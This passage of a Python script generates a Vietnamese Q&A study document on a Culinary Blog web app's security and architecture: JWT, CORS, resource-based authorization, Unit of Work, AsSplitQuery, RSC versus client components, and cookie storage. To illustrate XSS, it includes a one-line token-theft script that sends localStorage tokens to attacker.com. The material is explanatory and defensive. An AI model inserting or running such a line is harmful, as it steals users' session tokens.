             "– Authorization (Phân quyền truy cập - 'Bạn được phép làm gì?'): Diễn ra SAU khi đã xác thực thành công. Hệ thống kiểm tra xem người dùng đó có vai trò (Role: Admin, Author, User) hoặc có quyền sở hữu tài nguyên (Ownership) để thực hiện hành động đó hay không. Nếu không đủ quyền, API trả về mã lỗi HTTP 403 Forbidden."),
            ("Ví dụ trong Culinary Blog – Hành động CHỈ CẦN Authentication (bất kỳ ai đã đăng nhập hợp lệ đều làm được): ",
             "(1) Xem và cập nhật hồ sơ của chính mình: GET /api/v1/users/me và PUT /api/v1/users/me (trong UserEndpoints.cs dùng .RequireAuthorization()). "
             "(2) Đổi mật khẩu cá nhân: POST /api/v1/auth/change-password và Đăng xuất: POST /api/v1/auth/logout (trong AuthEndpoints.cs dùng .RequireAuthorization()). "
             "(3) Tạo một bản nháp công thức mới: POST /api/v1/recipes (dùng .RequireAuthorization(RecipeAuthorizationPolicies.AuthenticatedUser), trong đó hệ thống tự gán AuthorId = currentUserService.UserId)."),
            ("Ví dụ trong Culinary Blog – Hành động CẦN CẢ Authentication VÀ Authorization: ",
             "(1) Phân quyền theo vai trò (Role-based / Policy-based Authorization - AdminOnly): Các thao tác Quản lý danh sách người dùng (GET /api/v1/users), Đổi vai trò (PUT /api/v1/users/{id}/role), Khóa tài khoản (PUT /api/v1/users/{id}/status), Xem nhật ký hệ thống (GET /api/v1/audit-logs) và Thêm/Sửa/Xóa danh mục (POST/PUT/DELETE /api/v1/categories) đều gắn .RequireAuthorization(\"AdminOnly\"). Người dùng thường dù đã đăng nhập nhưng gọi vào sẽ bị chặn với lỗi 403 Forbidden. "
             "(2) Phân quyền theo tài nguyên (Resource-based Authorization - OwnerOrAdmin): Khi sửa, xuất bản, lưu trữ hoặc xóa một công thức cụ thể (PUT/DELETE /api/v1/recipes/{id}), hệ thống không chỉ kiểm tra đã đăng nhập mà còn nạp đối tượng Recipe từ DB lên và gọi authorizationService.AuthorizeAsync(httpContext.User, recipe, RecipeAuthorizationPolicies.OwnerOrAdmin) để đảm bảo chỉ chính tác giả tạo ra món ăn đó hoặc Admin mới được phép thao tác.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Program.cs – Cấu hình AddAuthentication(JwtBearer) và AddAuthorization với các Policy: AdminOnly, AuthorOrAdmin, AuthenticatedUser, RecipeOwnerOrAdmin]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/UserEndpoints.cs – Phân biệt .RequireAuthorization() ở /me và .RequireAuthorization(\"AdminOnly\") ở /{id}/role]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs – Kiểm tra authorizationService.AuthorizeAsync(..., RecipeAuthorizationPolicies.OwnerOrAdmin)]"
        ]
    )

    # CÂU 7
    add_question_block(
        doc,
        "Câu 7: Tại sao JWT là stateless? Ưu và nhược điểm của stateless authentication so với session-based authentication truyền thống là gì?",
        [
            ("Tại sao JWT (JSON Web Token) là Stateless (Phi trạng thái)? ",
             "Vì toàn bộ thông tin định danh và quyền hạn của người dùng (Claims như sub/userId, email, displayName, role, thời hạn exp) đã được đóng gói trực tiếp bên trong phần Payload của chuỗi JWT và được ký số bằng khóa bí mật (HMAC-SHA256) ở phần Signature. "
             "Khi Client gửi kèm JWT trong header Authorization: Bearer <token>, máy chủ Backend chỉ cần dùng khóa bí mật để kiểm tra chữ ký và thời hạn ngay trên CPU/RAM mà không cần phải tra cứu bảng Session trong Database ở mỗi request."),
            ("Ưu điểm của Stateless Authentication (JWT) so với Session-based truyền thống: ",
             "(1) Dễ dàng mở rộng ngang (Horizontal Scaling): Khi hệ thống chạy nhiều instance Backend phía sau Load Balancer, bất kỳ instance nào cũng tự xác thực được JWT mà không cần đồng bộ bộ nhớ Session. "
             "(2) Giảm tải truy vấn Database/Cache cho từng HTTP request thông thường. "
             "(3) Tương thích hoàn hảo với kiến trúc tách rời Frontend (Next.js ở cổng 3000) và Backend API (.NET 10 ở cổng 5075) hoặc ứng dụng Mobile."),
            ("Nhược điểm của Stateless Authentication (JWT): ",
             "(1) Không thể thu hồi (revoke) một Access Token ngay lập tức trước khi nó hết hạn nếu chỉ dùng thuần JWT (vì server không lưu trạng thái của Access Token). "
             "(2) Kích thước chuỗi JWT lớn hơn nhiều so với một Session ID ngắn gọn, làm tăng dung lượng header mỗi request."),
            ("Cách dự án Culinary Blog kết hợp để khắc phục nhược điểm của JWT: ",
             "Trong dự án, nhóm sử dụng mô hình kết hợp (Hybrid): Access Token là JWT Stateless có thời gian sống ngắn (cấu hình trong JwtService.cs với thuật toán HmacSha256, chứa các claim sub, email, jti, displayName, role), đi kèm với Refresh Token Stateful có thời hạn 7 ngày được băm SHA-256 lưu trong bảng RefreshTokens của PostgreSQL. "
             "Khi cần đăng xuất (Logout) hoặc khi Admin khóa tài khoản người dùng (UpdateUserStatusCommandHandler), hệ thống lập tức thu hồi (IsRevoked = true) toàn bộ Refresh Token của người đó trong DB; đồng thời cài đặt cơ chế xoay vòng token (Token Rotation) và phát hiện đánh cắp token (Token Theft Detection) tại RefreshTokenCommandHandler.cs.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Services/JwtService.cs – Phương thức GenerateAccessToken() và GenerateRefreshToken()]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Features/Auth/Commands/RefreshTokens/RefreshTokenCommandHandler.cs – Xử lý Token Rotation và Token Theft Detection]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Features/Users/Commands/UpdateUserStatus/UpdateUserStatusCommandHandler.cs – Thu hồi toàn bộ RefreshTokens khi khóa tài khoản]"
        ]
    )

    # CÂU 8
    add_question_block(
        doc,
        "Câu 8: Tại sao CORS không phải là biện pháp bảo mật API? Kẻ tấn công có thể bypass CORS không? Trong trường hợp nào?",
        [
            ("Tại sao CORS không phải là biện pháp bảo mật API? ",
             "CORS (Cross-Origin Resource Sharing) thực chất là một cơ chế của TRÌNH DUYỆT WEB nhằm nới lỏng chính sách Cùng nguồn gốc (Same-Origin Policy - SOP) một cách có kiểm soát. "
             "CORS chỉ bảo vệ người dùng cuối trên trình duyệt (ngăn một trang web độc hại như evil.com dùng JavaScript trong trình duyệt của nạn nhân để âm thầm đọc dữ liệu phản hồi từ API của hệ thống khác). "
             "CORS hoàn toàn KHÔNG phải là lớp tường lửa hay cơ chế xác thực bảo vệ bản thân máy chủ API."),
            ("Kẻ tấn công có thể bypass CORS không? Trong trường hợp nào? ",
             "CÓ! Kẻ tấn công hoàn toàn bỏ qua (bypass) được CORS một cách dễ dàng trong mọi trường hợp KHÔNG sử dụng trình duyệt web thông thường, bởi vì chính sách CORS chỉ do trình duyệt thực thi: "
             "(1) Gửi request trực tiếp từ các công cụ dòng lệnh hoặc phần mềm kiểm thử API như cURL, Postman, Insomnia, HTTPie. "
             "(2) Viết script tấn công bằng Python (requests), Node.js (axios/fetch trên server), C# HttpClient, Go... gọi thẳng tới địa chỉ IP/URL của Backend API. Các công cụ này không bao giờ kiểm tra header Access-Control-Allow-Origin và thậm chí có thể giả mạo (spoof) header Origin: http://localhost:3000 bất kỳ. "
             "(3) Sử dụng một máy chủ trung gian (Backend Proxy Server) để gọi API rồi trả kết quả về."),
            ("Liên hệ thực tế cách dự án Culinary Blog cấu hình CORS và bảo vệ API: ",
             "Trong Program.cs (dòng 104–124), nhóm cấu hình 2 chính sách CORS rõ ràng: DevelopmentPolicy (cho phép Origin http://localhost:3000 và http://127.0.0.1:3000 của Next.js) và ProductionPolicy (chỉ cho phép tên miền cấu hình trong Cors:AllowedOrigins). "
             "Tuy nhiên, vì hiểu rõ CORS không bảo vệ được API trước Postman/cURL, nhóm đã bảo vệ Backend bằng các lớp bảo mật thực sự phía Server: Xác thực JWT Bearer, Phân quyền RBAC & Resource-based Authorization, Rate Limiting (Fixed Window 100 req/phút cho API chung và 5 req/phút cho Login/ForgotPassword tại RateLimitingExtensions.cs), cùng SecurityHeadersMiddleware.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Program.cs – Cấu hình AddCors với DevelopmentPolicy và ProductionPolicy (dòng 104–124)]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Extensions/RateLimitingExtensions.cs – Cấu hình Rate Limiting chống brute-force trực tiếp vào API]"
        ]
    )

    # CÂU 9
    add_question_block(
        doc,
        "Câu 9: Resource-based authorization là gì? Hãy nêu 1 ví dụ trong ứng dụng Culinary Blog và 1 ví dụ khác ngoài ứng dụng này.",
        [
            ("Khái niệm Resource-based Authorization (Phân quyền dựa trên tài nguyên): ",
             "Là mô hình phân quyền mà quyết định 'cho phép hay từ chối' không chỉ dựa vào vai trò (Role) trong Token của người dùng, mà phụ thuộc trực tiếp vào dữ liệu thuộc tính của chính đối tượng tài nguyên (Resource/Entity) đang bị tác động (ví dụ: kiểm tra xem người dùng hiện tại có phải là chủ sở hữu AuthorId của bản ghi đó hay không). "
             "Đây là cơ chế cốt lõi để phòng chống lỗ hổng bảo mật nguy hiểm số 1 trong OWASP API Security Top 10: BOLA (Broken Object Level Authorization / IDOR)."),
            ("Ví dụ thực tế trong ứng dụng Culinary Blog: ",
             "Trong dự án, cả Đầu bếp A (chef.hieu@culinary.com) và Đầu bếp B (chef.khai@culinary.com) đều có chung vai trò là Author. Nếu chỉ kiểm tra Role == 'Author', Đầu bếp A có thể lấy ID công thức của Đầu bếp B rồi gọi PUT /api/v1/recipes/{id} hoặc DELETE /api/v1/recipes/{id} để sửa hoặc xóa mất bài của Đầu bếp B! "
             "Để chặn đứng lỗ hổng này, trong RecipeEndpoints.cs, trước khi cho phép Sửa (Update), Xuất bản (Publish), Lưu trữ (Archive) hay Xóa (Delete) một công thức, hệ thống đều: "
             "Bước 1: Truy vấn thực thể Recipe từ CSDL lên bộ nhớ (var recipe = await unitOfWork.Recipes.GetByIdAsync(id, ct)). "
             "Bước 2: Gọi IAuthorizationService với RecipeOwnerOrAdminHandler (trong file RecipeAuthorization.cs và RecipeAuthorizationHandler.cs) để kiểm tra điều kiện: Người dùng hiện tại phải có Role là Admin HOẶC userId trong JWT phải trùng khớp hoàn toàn với recipe.AuthorId. Nếu không khớp, API trả về ngay 403 Forbidden."),
            ("Ví dụ khác ngoài ứng dụng Culinary Blog: ",
             "Trong hệ thống Thương mại điện tử hoặc Ngân hàng số: Hai khách hàng A và B đều có cùng Role là 'Customer'. Khi gọi API GET /api/v1/orders/{orderId} để xem chi tiết hóa đơn hoặc hủy đơn hàng, hệ thống bắt buộc phải nạp đối tượng Order lên để kiểm tra order.CustomerId == currentUser.Id (hoặc nhân viên CSKH). Khách hàng A tuyệt đối không được xem hay hủy đơn hàng của khách hàng B.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Authorization/RecipeAuthorization.cs – Class RecipeOwnerOrAdminHandler kế thừa AuthorizationHandler<RecipeOwnerOrAdminRequirement, Recipe>]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Authorization/RecipeAuthorizationHandler.cs – Kiểm tra resource.AuthorId == userId hoặc Role Admin]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs – Các endpoint MapPut, MapPost(\"/publish\"), MapPost(\"/archive\"), MapDelete gọi authorizationService.AuthorizeAsync()]"
        ]
    )

    # CÂU 10
    add_question_block(
        doc,
        "Câu 10: Tại sao trong Clean Architecture, chúng ta cần Repository Pattern thêm vào phía trên EF Core thay vì dùng DbContext trực tiếp? Hãy giải thích từ góc độ testability và Dependency Inversion.",
        [
            ("Đặt vấn đề: ",
             "Nhiều người thắc mắc rằng bản thân DbContext và DbSet<T> của Entity Framework Core đã là một dạng cài đặt của Unit of Work và Repository rồi, tại sao trong Clean Architecture lại cần viết thêm IRecipeRepository và RecipeRepository bọc bên ngoài?"),
            ("Giải thích từ góc độ Dependency Inversion Principle (DIP): ",
             "(1) Tách biệt tầng Application khỏi chi tiết của ORM (EF Core / Npgsql): Ví dụ trong dự án của nhóm, truy vấn tìm kiếm công thức sử dụng các hàm đặc thù của PostgreSQL như EF.Functions.PlainToTsQuery(\"simple\", keyword), SearchVector.Matches(tsQuery) và .AsSplitQuery(). "
             "Nếu viết trực tiếp các câu lệnh này trong tầng Application, tầng Application sẽ bị phụ thuộc chặt vào Npgsql.EntityFrameworkCore.PostgreSQL. Khi bọc chúng vào trong RecipeRepository (ở tầng Infrastructure) thông qua interface IRecipeRepository (ở tầng Application), tầng Application hoàn toàn sạch bóng công nghệ CSDL. "
             "(2) Tập trung và tái sử dụng các câu truy vấn phức tạp: Ví dụ hàm GetByIdWithDetailsAsync() luôn cần .AsSplitQuery().Include(Category).Include(Author).Include(Steps).Include(Ingredients).Include(Images). Nhờ đặt trong RecipeRepository, mọi Handler và Endpoint chỉ cần gọi một dòng duy nhất mà không phải lặp lại câu lệnh Include ở nhiều nơi."),
            ("Giải thích từ góc độ Testability (Khả năng kiểm thử): ",
             "Khi viết Unit Test cho các Handler (như SearchRecipesQueryHandler hay CreateRecipeCommandHandler), việc mock một interface gọn nhẹ như IRecipeRepository / IUnitOfWork dễ dàng, tường minh và chạy nhanh hơn rất nhiều so với việc phải dựng DbContext thật hoặc xử lý các hàm mở rộng tĩnh của EF Core (như PlainToTsQuery hay SearchVector.Matches vốn không chạy được trên EF Core InMemory Provider!)."),
            ("Liên hệ thực tế trong dự án Culinary Blog: ",
             "Trong dự án, nhóm định nghĩa IRecipeRepository tại tầng Application và cài đặt RecipeRepository tại tầng Infrastructure. Nhờ vậy, khi chạy Unit Test bằng InMemory hoặc Mock, các bài test chạy chỉ trong vài mili-giây mà không bị vướng hàm đặc thù của PostgreSQL.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/Interfaces/IRecipeRepository.cs – Interface trừu tượng cho các thao tác truy vấn Recipe]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Repositories/RecipeRepository.cs – Đóng gói toàn bộ truy vấn AsSplitQuery, Include và Full-Text Search PlainToTsQuery]"
        ]
    )


def build_part1_q11_to_q20(doc):
    # CÂU 11
    add_question_block(
        doc,
        "Câu 11: Unit of Work Pattern giải quyết vấn đề gì mà Repository Pattern một mình không giải quyết được? Cho ví dụ một use case cụ thể trong Culinary Blog.",
        [
            ("Vấn đề khi chỉ dùng Repository Pattern đơn lẻ: ",
             "Repository Pattern chỉ đóng vai trò thao tác truy vấn và thêm/sửa/xóa trên một Aggregate hoặc một nhóm thực thể đơn lẻ (ví dụ RecipeRepository). "
             "Nếu mỗi phương thức trong Repository (như AddAsync, Update, Remove) đều tự gọi SaveChangesAsync() ngay bên trong nó, thì khi một nghiệp vụ cần thay đổi nhiều bảng cùng lúc, ta sẽ không thể gom chúng vào chung một giao tác nguyên tử (Atomic Transaction). Nếu bước thứ 2 bị lỗi, bước thứ 1 đã lỡ lưu xuống Database gây sai lệch dữ liệu (Data Inconsistency)."),
            ("Unit of Work Pattern giải quyết vấn đề gì? ",
             "Unit of Work đứng ở tầng cao hơn để quản lý danh sách toàn bộ các thay đổi (Change Tracking) trên nhiều đối tượng/Repository khác nhau trong suốt một Business Use Case, và chỉ thực hiện commit xuống Database đúng một lần duy nhất thông qua lệnh unitOfWork.SaveChangesAsync(). "
             "Nhờ đó đảm bảo tính nguyên tử (All-or-Nothing): hoặc tất cả các thay đổi cùng thành công, hoặc nếu có lỗi thì toàn bộ sẽ được rollback."),
            ("Ví dụ Use Case cụ thể trong dự án Culinary Blog: ",
             "(1) Use Case Đặt ảnh bìa chính cho công thức (SetPrimaryRecipeImageCommandHandler) hoặc Thêm/Cập nhật/Xóa công thức (CreateRecipeCommandHandler, UpdateRecipeCommandHandler, PublishRecipeCommandHandler): "
             "Trong Recipe.SetPrimaryImage(image), Domain phải bỏ đánh dấu IsPrimary = false của toàn bộ các bức ảnh cũ và bật IsPrimary = true cho bức ảnh mới, đồng thời khi gọi _unitOfWork.SaveChangesAsync(), AuditLogInterceptor sẽ tự động sinh thêm các bản ghi AuditLog tương ứng trong cùng một giao tác. "
             "Nhờ UnitOfWork.SaveChangesAsync(), cả việc cập nhật trạng thái các bức ảnh trong bảng RecipeImages, cập nhật Recipe, lẫn việc chèn bản ghi vào bảng AuditLogs đều được EF Core thực thi trong một Transaction duy nhất."),
            ("Kết luận ghi nhớ: ",
             "Repository lo việc 'thao tác trên tập thực thể nào', còn Unit of Work lo việc 'khi nào thì commit toàn bộ thay đổi xuống CSDL trong một giao tác an toàn'.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/Interfaces/IUnitOfWork.cs – Định nghĩa IUnitOfWork quản lý IRecipeRepository Recipes và SaveChangesAsync()]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Repositories/UnitOfWork.cs – Cài đặt UnitOfWork dùng chung một CulinaryBlogDbContext]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Application/Features/Recipes/Handlers/UpdateRecipeCommandHandler.cs – Gọi _unitOfWork.Recipes.Update(recipe) và _unitOfWork.SaveChangesAsync()]"
        ]
    )

    # CÂU 12
    add_question_block(
        doc,
        "Câu 12: Giải thích Cartesian Explosion xảy ra như thế nào khi Include nhiều collection. Với recipe có 10 steps và 15 ingredients, số rows trong kết quả SQL không dùng AsSplitQuery() là bao nhiêu? So sánh với khi dùng AsSplitQuery().",
        [
            ("Giải thích hiện tượng Cartesian Explosion (Bùng nổ tích Đề-các): ",
             "Khi dùng EF Core để truy vấn một thực thể cha (Recipe) và dùng .Include() để nạp đồng thời nhiều danh sách con (Multiple Collection Navigations ở cùng cấp 1-nhiều như Steps, Ingredients, Images), theo mặc định (Single Query Mode), EF Core sẽ gộp tất cả vào một câu lệnh SQL duy nhất dùng nhiều phép LEFT JOIN. "
             "Vì Steps và Ingredients không có quan hệ khóa ngoại trực tiếp với nhau mà chỉ cùng trỏ về RecipeId, phép JOIN ngang giữa chúng sẽ tạo ra tích Đề-các (Cartesian Product): mỗi một dòng của bảng Steps sẽ bị nhân bản ghép cặp với toàn bộ các dòng của bảng Ingredients."),
            ("Tính toán cụ thể với Recipe có 10 Steps và 15 Ingredients: ",
             "– Trường hợp KHÔNG dùng AsSplitQuery() (Single Query với LEFT JOIN): "
             "Số dòng (rows) trả về từ câu lệnh SQL sẽ là tích số: 1 (Recipe) x 10 (Steps) x 15 (Ingredients) = 150 dòng (rows)! "
             "(Thậm chí nếu công thức đó có thêm 3 bức ảnh trong bảng Images được Include cùng lúc như trong dự án, số dòng sẽ vọt lên 10 x 15 x 3 = 450 dòng!). Trong 150 dòng này, toàn bộ thông tin nặng của Recipe (như Title, Description, Instructions) và các bước nấu bị lặp đi lặp lại 15 lần, gây lãng phí băng thông mạng giữa DB và Backend cũng như tốn bộ nhớ để EF Core khử trùng lặp (deduplication)."),
            ("So sánh với khi DÙNG AsSplitQuery(): ",
             "– Khi thêm .AsSplitQuery(), EF Core sẽ tách câu truy vấn thành các câu lệnh SELECT riêng biệt cho từng bảng: "
             "+ Query 1 (Bảng Recipes & Category): trả về 1 dòng.\n"
             "+ Query 2 (Bảng RecipeSteps): trả về đúng 10 dòng.\n"
             "+ Query 3 (Bảng RecipeIngredients): trả về đúng 15 dòng.\n"
             "-> Tổng số dòng dữ liệu trả về qua mạng chỉ là: 1 + 10 + 15 = 26 dòng (giảm gần 6 lần so với 150 dòng của Single Query) và không có bất kỳ dữ liệu nào bị nhân bản dư thừa!"),
            ("Liên hệ thực tế trong dự án Culinary Blog: ",
             "Trong file RecipeRepository.cs (phương thức GetByIdWithDetailsAsync ở dòng 24 và GetBySlugWithDetailsAsync ở dòng 40), khi nạp chi tiết một công thức cùng lúc với Category, Author, Steps, Ingredients và Images, nhóm đã chủ động đặt .AsSplitQuery() ngay đầu truy vấn để triệt tiêu hoàn toàn hiện tượng Cartesian Explosion.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/Repositories/RecipeRepository.cs – Phương thức GetByIdWithDetailsAsync() và GetBySlugWithDetailsAsync() sử dụng .AsSplitQuery() ở dòng 24 và 40]"
        ]
    )

    # CÂU 13
    add_question_block(
        doc,
        "Câu 13: Giải thích sự khác biệt cốt lõi giữa React Server Components và Client Components về bundle size và khả năng fetch data. Trong Culinary Blog, trang/component nào nên là RSC và component nào cần \"use client\"?",
        [
            ("Khác biệt cốt lõi về Bundle Size (Kích thước gói JavaScript gửi xuống trình duyệt): ",
             "– React Server Components (RSC - mặc định trong Next.js App Router): Chỉ thực thi trên máy chủ (Server). Toàn bộ mã nguồn của RSC và các thư viện nặng mà nó import sẽ KHÔNG bị đóng gói vào JavaScript bundle gửi xuống trình duyệt (Zero Bundle Size impact). Trình duyệt chỉ nhận về HTML đã render và luồng dữ liệu RSC Payload nhẹ nhàng. "
             "– Client Components (có khai báo chỉ thị 'use client' ở đầu file): Mã JavaScript của component phải được tải xuống trình duyệt để thực hiện quá trình Hydration, gắn Event Listeners và quản lý trạng thái tương tác, do đó làm tăng kích thước JS Bundle."),
            ("Khác biệt cốt lõi về Khả năng Fetch Data: ",
             "– RSC: Có thể là một hàm bất đồng bộ (async function Page()), gọi fetch dữ liệu trực tiếp trên môi trường Server (nằm gần Backend/DB hơn, độ trễ thấp, có thể dùng biến môi trường bí mật trên server mà không sợ lộ ra trình duyệt). "
             "– Client Components: Không thể là async component; phải fetch dữ liệu từ phía trình duyệt thông qua các hook như TanStack Query (useQuery) hoặc useEffect sau khi component đã mount."),
            ("Phân loại trong dự án Culinary Blog – Trang/Component nào là RSC và Component nào cần 'use client'? ",
             "– Các trang/component giữ vai trò RSC (Server Component - không có 'use client'): Các khung bố cục tĩnh, SEO Metadata, và trang bao bọc cấp cao như RootLayout (src/app/layout.tsx), MainLayout (src/app/(main)/layout.tsx), CategoriesLayout (src/app/(categories)/layout.tsx), trang vỏ CategoriesPage (src/app/(categories)/categories/page.tsx), trang vỏ CreateRecipePage (src/app/(dashboard)/recipes/new/page.tsx) và các component hiển thị thông số thuần túy như RecipeQuickStats.tsx, RecipeNutrition.tsx. "
             "– Các component bắt buộc cần chỉ thị 'use client': Là những nơi có sử dụng React Hooks (useState, useEffect, useMemo), bắt sự kiện onClick/onChange/onSubmit, dùng Zustand store hoặc TanStack Query như: "
             "+ CreateRecipeWizard.tsx (quản lý form 4 bước với React Hook Form + Zod và kéo thả file ảnh ImageUploader).\n"
             "+ CookingModeModal.tsx (quản lý bộ đếm ngược thời gian nấu ăn setInterval, phím tắt bàn phím, chuyển bước).\n"
             "+ RecipeIngredients.tsx (nút bấm tăng/giảm khẩu phần ăn động và đánh dấu checkbox nguyên liệu đã chuẩn bị).\n"
             "+ CommentSection.tsx (chọn sao đánh giá, nhập bình luận và thả tim).\n"
             "+ Các trang quản trị tương tác: AdminUsersPage (/dashboard/users), AdminCategoriesPage (/dashboard/categories), AuditLogsPage (/dashboard/logs).")
        ],
        [
            "[Tham chiếu: culinary-blog/src/frontend/src/app/layout.tsx & src/app/(categories)/categories/page.tsx – Các Server Components (RSC) giữ nhiệm vụ dựng khung layout và Suspense]",
            "[Tham chiếu: culinary-blog/src/frontend/src/components/recipe-detail/RecipeNutrition.tsx & RecipeQuickStats.tsx – Các component trình bày dữ liệu không cần 'use client']",
            "[Tham chiếu: culinary-blog/src/frontend/src/app/(dashboard)/recipes/new/CreateRecipeWizard.tsx & src/components/recipe-detail/CookingModeModal.tsx – Các Client Components dùng 'use client' cho tương tác phức tạp]"
        ]
    )

    # CÂU 14
    add_question_block(
        doc,
        "Câu 14: Auth.js lưu session trong HTTP-only cookie thay vì localStorage. Giải thích tại sao đây là lựa chọn bảo mật hơn. XSS ảnh hưởng khác nhau như thế nào đến hai cách lưu trữ này? Điều gì thay đổi khi accessToken của backend được đưa vào session?",
        [
            ("Tại sao lưu Session trong HTTP-only Cookie bảo mật hơn localStorage? ",
             "Cookie được gắn cờ HttpOnly (cùng với Secure và SameSite=Lax/Strict) do trình duyệt tự động quản lý và đính kèm ở tầng giao thức HTTP. Đặc tính quan trọng nhất của cờ HttpOnly là cấm hoàn toàn mọi đoạn mã JavaScript chạy trên trang web truy cập vào cookie đó thông qua thuộc tính document.cookie."),
            ("Tác động khác nhau của lỗ hổng XSS (Cross-Site Scripting) lên hai cách lưu trữ: ",
             "– Đối với localStorage: Nếu trang web không may bị dính một lỗ hổng XSS (ví dụ từ một gói thư viện bên thứ 3 hoặc nội dung chưa lọc kỹ), kẻ tấn công chỉ cần chèn 1 dòng script: fetch('https://attacker.com?t=' + localStorage.getItem('token')) là đánh cắp được toàn bộ Access Token và Refresh Token của người dùng để mang sang máy khác sử dụng toàn quyền. "
             "– Đối với HTTP-only Cookie: Ngay cả khi kẻ tấn công thực thi được mã độc JavaScript (XSS) trên trình duyệt của nạn nhân, đoạn mã đó cũng KHÔNG THỂ đọc hay xuất chuỗi token nằm trong HTTP-only Cookie ra ngoài máy chủ của hacker được."),
            ("Điều gì thay đổi khi accessToken của Backend (.NET 10) được đưa vào Session của Auth.js? ",
             "Trong kiến trúc tách rời Frontend (Next.js) và Backend (.NET API), trong file src/auth.ts của nhóm: "
             "– Ở callback jwt({ token, user }), sau khi gọi authService.login() thành công, accessToken và refreshToken của Backend được mã hóa lưu vào trong JWE HTTP-only Cookie của Auth.js. "
             "– Tuy nhiên, khi callback session({ session, token }) gán (session.user as any).accessToken = token.accessToken để các Client Component (hoặc Axios Interceptor) đọc được qua hook useSession() và gắn vào header Authorization: Bearer <accessToken> gọi trực tiếp sang cổng 5075 của Backend, thì lúc này accessToken đã được phơi bày (exposed) vào bộ nhớ JavaScript phía Client. "
             "– Do đó, nếu muốn bảo mật tuyệt đối không lộ accessToken ra Client JS, ta chỉ nên giữ token ở callback jwt() trên Server Next.js (hoặc gọi API thông qua Next.js Server Actions / Route Handlers đóng vai trò Backend-For-Frontend - BFF), đồng thời luôn giữ thời gian sống (TTL) của Access Token thật ngắn (15 phút như cấu hình trong dự án).")
        ],
        [
            "[Tham chiếu: culinary-blog/src/frontend/src/auth.ts – Cấu hình NextAuth với session strategy 'jwt' cùng hai callbacks jwt() và session() (dòng 53–78)]",
            "[Tham chiếu: culinary-blog/src/frontend/src/stores/auth-store.ts – Cấu hình ACCESS_TOKEN_TTL_MINUTES = 15 phút để giới hạn rủi ro của Access Token phía Client]"
        ]
    )

    # CÂU 15
    add_question_block(
        doc,
        "Câu 15: Phân biệt Server State, Client State, URL State và Form State. Với mỗi loại, giải thích tại sao công cụ được đề xuất (TanStack Query, Zustand, URL params, React Hook Form) là phù hợp nhất.",
        [
            ("1. Server State (Trạng thái dữ liệu từ máy chủ) -> Công cụ tối ưu: TanStack Query (React Query v5): ",
             "– Bản chất: Là dữ liệu nằm trên Backend/Database (như danh sách công thức, chi tiết món ăn, danh mục, nhật ký audit logs) được tải bất đồng bộ về Client, có thể bị người dùng khác thay đổi bất cứ lúc nào và có nguy cơ lỗi thời (stale). "
             "– Tại sao dùng TanStack Query? Vì nó tự động giải quyết bài toán Caching theo queryKey, Stale-While-Revalidate, gộp các request trùng lặp, tự động làm mới dữ liệu (invalidateQueries) sau khi thêm/xóa và giữ dữ liệu trang cũ mượt mà (placeholderData) khi chuyển trang. "
             "– Trong dự án: Nhóm sử dụng useRecipes, useRecipeDetail (trong src/hooks/queries/useRecipes.ts), useCategories (src/hooks/queries/useCategories.ts) và useAuditLogs (src/hooks/queries/useAuditLogs.ts)."),
            ("2. Client State (Trạng thái giao diện toàn cục phía trình duyệt) -> Công cụ tối ưu: Zustand: ",
             "– Bản chất: Là trạng thái thuộc riêng về phiên làm việc trên trình duyệt của người dùng hiện tại (như danh sách thông báo Toast đang bật, trạng thái đóng/mở Sidebar, trạng thái phiên đăng nhập đã hydrate). "
             "– Tại sao dùng Zustand? Vì Zustand cực kỳ gọn nhẹ, không cần bọc nhiều tầng Context Provider gây re-render toàn cây component, hỗ trợ selector chính xác và tích hợp sẵn middleware persist. "
             "– Trong dự án: Nhóm sử dụng useUIStore (src/stores/useUIStore.ts quản lý hệ thống Toast notifications và Sidebar) và useAuthStore (src/stores/auth-store.ts)."),
            ("3. URL State (Trạng thái trên thanh địa chỉ trình duyệt) -> Công cụ tối ưu: URL Search Params (useSearchParams / useRouter): ",
             "– Bản chất: Là các tham số bộ lọc tìm kiếm, phân trang và sắp xếp nằm ngay trên URL (ví dụ: /recipes?search=pho&category=mon-nuoc&page=2 hoặc /dashboard?tab=security). "
             "– Tại sao dùng URL Params? Để người dùng có thể nhấn F5 (Refresh) mà không bị mất bộ lọc đang chọn, có thể copy đường link chia sẻ kết quả tìm kiếm cho người khác, và sử dụng được nút Back/Forward của trình duyệt. "
             "– Trong dự án: Nhóm cài đặt hook useRecipeSearch (src/hooks/search/useRecipeSearch.ts) và sử dụng useSearchParams trên các trang /recipes, /categories, /dashboard, /profile."),
            ("4. Form State (Trạng thái biểu mẫu nhập liệu) -> Công cụ tối ưu: React Hook Form + Zod: ",
             "– Bản chất: Là trạng thái cục bộ của các ô input đang gõ, trạng thái dirty/touched, đang submit và danh sách lỗi validation của từng trường. "
             "– Tại sao dùng React Hook Form + Zod? Vì React Hook Form sử dụng cơ chế Uncontrolled Inputs giúp khi gõ phím vào một ô không làm re-render toàn bộ form lớn, kết hợp hoàn hảo với useFieldArray cho danh sách động và zodResolver để kiểm tra kiểu dữ liệu chặt chẽ. "
